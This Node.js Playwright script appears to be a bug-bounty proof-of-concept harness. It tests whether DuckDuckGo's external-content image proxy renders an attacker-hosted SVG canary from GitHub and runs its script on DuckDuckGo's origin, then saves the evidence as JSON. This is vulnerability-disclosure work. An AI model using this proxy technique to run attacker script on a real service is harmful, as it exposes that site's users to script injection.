#!/usr/bin/env node
import fs from "node:fs/promises";
import { chromium } from "playwright";

const marker = "DDG_SVG_CANARY_20261226_84C1D2";
const scriptMarker = "EXECUTED_20261226_84C1D2";
const raw =
  "https://raw.githubusercontent.com/yunshingng/runtime/" +
  "ddg-android-bridge-proof/ddg-bridge-proof/canary/external-content-svg-canary.svg";
const target =
  "https://external-content.duckduckgo.com/iu/?u=" +
  encodeURIComponent(raw) +
  "&f=1";

const result = {
  test: "single benign external-content SVG canary",
  target,
  canaryUrl: raw,
  expectedMarker: marker,
  expectedScriptMarker: scriptMarker,
  status: null,
  contentType: null,
  securityHeaders: {},
  finalUrl: null,
  documentDomain: null,
  canaryBodyPresent: false,
  scriptExecuted: false,
  classification: "NOT_REPRODUCED",
  error: null,
};

let browser;
try {
  browser = await chromium.launch({ headless: true });
  const context = await browser.newContext({
    ignoreHTTPSErrors: false,
    javaScriptEnabled: true,
    serviceWorkers: "block",
  });
  const page = await context.newPage();

  await page.route("https://external-content.duckduckgo.com/iu/**", (route) =>
    route.continue({
      headers: {
        ...route.request().headers(),
        "x-bug-bounty": "HackerOne-vincent0714",
      },
    }),
  );

  const response = await page.goto(target, {
    waitUntil: "domcontentloaded",
    timeout: 45000,
  }).catch((error) => {
    result.error = String(error);
    return null;
  });

  if (response) {
    const headers = response.headers();
    result.status = response.status();
    result.contentType = headers["content-type"] ?? null;
    for (const key of ["x-content-type-options", "content-security-policy",
                       "content-disposition", "x-frame-options", "location"]) {
      if (headers[key]) result.securityHeaders[key] = headers[key];
    }
  }

  result.finalUrl = page.url();
  const state = await page.evaluate(() => ({
    domain: document.domain,
    text: document.documentElement?.textContent ?? "",
    marker: document.documentElement?.getAttribute("data-ddg-svg-canary") ?? null,
  })).catch((error) => {
    result.error = result.error ?? String(error);
    return null;
  });

  if (state) {
    result.documentDomain = state.domain;
    result.canaryBodyPresent = state.text.includes(marker);
    result.scriptExecuted = state.marker === scriptMarker;
  }

  const host = (() => {
    try { return new URL(result.finalUrl).hostname; } catch { return ""; }
  })();
  if (host === "external-content.duckduckgo.com" &&
      result.canaryBodyPresent && result.scriptExecuted) {
    result.classification = "ATTACKER_SVG_AND_SCRIPT_EXECUTED_ON_DDG_ORIGIN";
  } else if (host === "external-content.duckduckgo.com" && result.canaryBodyPresent) {
    result.classification = "ATTACKER_SVG_CONTENT_ON_DDG_ORIGIN_SCRIPT_NOT_CONFIRMED";
  }
} catch (error) {
  result.error = String(error);
} finally {
  if (browser) await browser.close();
}

await fs.mkdir("evidence", { recursive: true });
await fs.writeFile("evidence/external-content-svg-canary.json",
  JSON.stringify(result, null, 2) + "\n");
console.log(JSON.stringify(result, null, 2));
